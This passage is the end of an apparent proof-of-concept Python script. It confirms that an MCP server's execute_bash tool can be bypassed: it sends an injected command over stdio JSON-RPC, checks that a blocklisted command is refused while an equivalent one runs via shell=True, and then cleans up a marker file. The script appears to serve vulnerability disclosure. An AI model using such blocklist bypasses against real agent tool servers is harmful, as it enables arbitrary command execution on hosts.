        not POC_DIR.exists(),
        POC_DIR_DISPLAY + " no longer exists",
    )


def run_stdio_attack(state):
    section("[STEP 5] Real MCP stdio protocol path: launch the server process and call_tool")
    runtime = state.get("runtime")
    sandbox = state.get("sandbox")
    if runtime is None or sandbox is None or not state.get("ready"):
        fail_all(STDIO_CHECKS, "target runtime not ready")
        return

    remove_marker()
    command = build_marker_command()
    print("  injected command (stdio JSON-RPC): %s" % command)
    try:
        data = asyncio.run(
            asyncio.wait_for(
                _stdio_roundtrip_async(runtime, sandbox, command),
                timeout=150,
            )
        )
    except Exception as exc:
        fail_all(STDIO_CHECKS, "%s: %s" % (type(exc).__name__, exc))
        return

    check(
        STDIO_CHECKS[0],
        data.get("server_name") == "code-implementation-server",
        "serverInfo=%r/%r"
        % (data.get("server_name"), data.get("server_version")),
    )

    tool_names = data.get("tools") or []
    check(
        STDIO_CHECKS[1],
        "execute_bash" in tool_names,
        "tools=%r" % (tool_names,),
    )

    ws_data = parse_json(data.get("ws_text") or "")
    check(
        STDIO_CHECKS[2],
        ws_data.get("status") == "success",
        brief(data.get("ws_text") or ""),
    )

    blocked_data = parse_json(data.get("blocked_text") or "")
    check(
        STDIO_CHECKS[3],
        blocked_data.get("status") == "error"
        and "Dangerous command execution prohibited"
        in str(blocked_data.get("message", "")),
        brief(data.get("blocked_text") or ""),
    )

    attack_data = parse_json(data.get("attack_text") or "")
    check(
        STDIO_CHECKS[4],
        attack_data.get("status") == "success"
        and attack_data.get("return_code") == 0,
        brief(data.get("attack_text") or ""),
    )

    check(
        STDIO_CHECKS[5],
        MARKER.exists() and read_marker() == MARKER_CONTENT,
        MARKER_DISPLAY,
    )


# ============================================================
# Cleanup and summary
# ============================================================


def cleanup(state):
    """Clean up all test artifacts (marker + test directory + sandbox + possible generated-directory leftovers)."""
    info = {}
    remove_marker()
    info["marker_removed"] = not MARKER.exists()

    if POC_DIR.exists():
        shutil.rmtree(str(POC_DIR), ignore_errors=True)
    info["poc_dir_removed"] = not POC_DIR.exists()

    sandbox = state.get("sandbox")
    if sandbox is not None:
        shutil.rmtree(str(sandbox), ignore_errors=True)
    info["sandbox_removed"] = sandbox is None or not Path(sandbox).exists()

    # Protective rollback: if set_workspace failed and execute_bash created a
    # generate_code directory under the runtime itself (absent before the attack),
    # delete it only when empty, to avoid removing target artifacts by mistake.
    runtime = state.get("runtime")
    if runtime is not None and not state.get("generate_code_preexisting", True):
        generate_code = Path(runtime) / "generate_code"
        try:
            if generate_code.is_dir() and not any(generate_code.iterdir()):
                generate_code.rmdir()
        except Exception:
            pass
    return info


def run_cleanup_checks(state, info):
    section("[STEP 6] Cleanup and rollback")
    check(CLEANUP_CHECKS[0], info.get("marker_removed", False), MARKER_DISPLAY)
    check(CLEANUP_CHECKS[1], info.get("poc_dir_removed", False), POC_DIR_DISPLAY)
    check(
        CLEANUP_CHECKS[2],
        info.get("sandbox_removed", False),
        "<TEMP>\\poc_ws_*",
    )

    sandbox = state.get("sandbox")
    check(
        CLEANUP_CHECKS[3],
        (not MARKER.exists())
        and (not POC_DIR.exists())
        and (sandbox is None or not Path(sandbox).exists()),
        "",
    )


def main():
    ok, detail = ensure_interpreter()
    if not ok:
        print(C["red"] + "[FAIL] " + safe(detail) + C["reset"])
        return 1

    banner()

    state = {"runtime": None, "cis": None, "sandbox": None, "ready": False}
    cleanup_info = {}
    try:
        run_preflight(state)
        if state.get("ready"):
            run_baseline(state)
            run_blacklist_control(state)
            run_attack(state)
            run_destructive_bypass(state)
            run_stdio_attack(state)
        else:
            fail_all(BASELINE_CHECKS, "prerequisites not ready")
            fail_all(BLACKLIST_CHECKS, "prerequisites not ready")
            fail_all(ATTACK_CHECKS, "prerequisites not ready")
            fail_all(DESTRUCTIVE_CHECKS, "prerequisites not ready")
            fail_all(STDIO_CHECKS, "prerequisites not ready")
    except Exception as exc:
        check(
            "workflow not interrupted by an exception",
            False,
            "%s: %s" % (type(exc).__name__, exc),
        )
    finally:
        cleanup_info = cleanup(state)

    run_cleanup_checks(state, cleanup_info)

    print()
    print(C["cyan"] + "=" * 80 + C["reset"])
    print(f"{C['cyan']}  Result: {PASSED} passed / {FAILED} failed{C['reset']}")
    print(C["cyan"] + "=" * 80 + C["reset"])
    if FAILED == 0:
        print(
            f"  {C['green']}*** Vulnerability confirmed: the execute_bash weak blocklist is bypassed by equivalent commands; "
            f"unsanitized commands run via shell=True with host privileges (marker evidence) ***"
            f"{C['reset']}"
        )
        return 0
    print(f"  {C['red']}*** Verification failed: some steps did not pass ***{C['reset']}")
    return 1


if __name__ == "__main__":
    sys.exit(main())
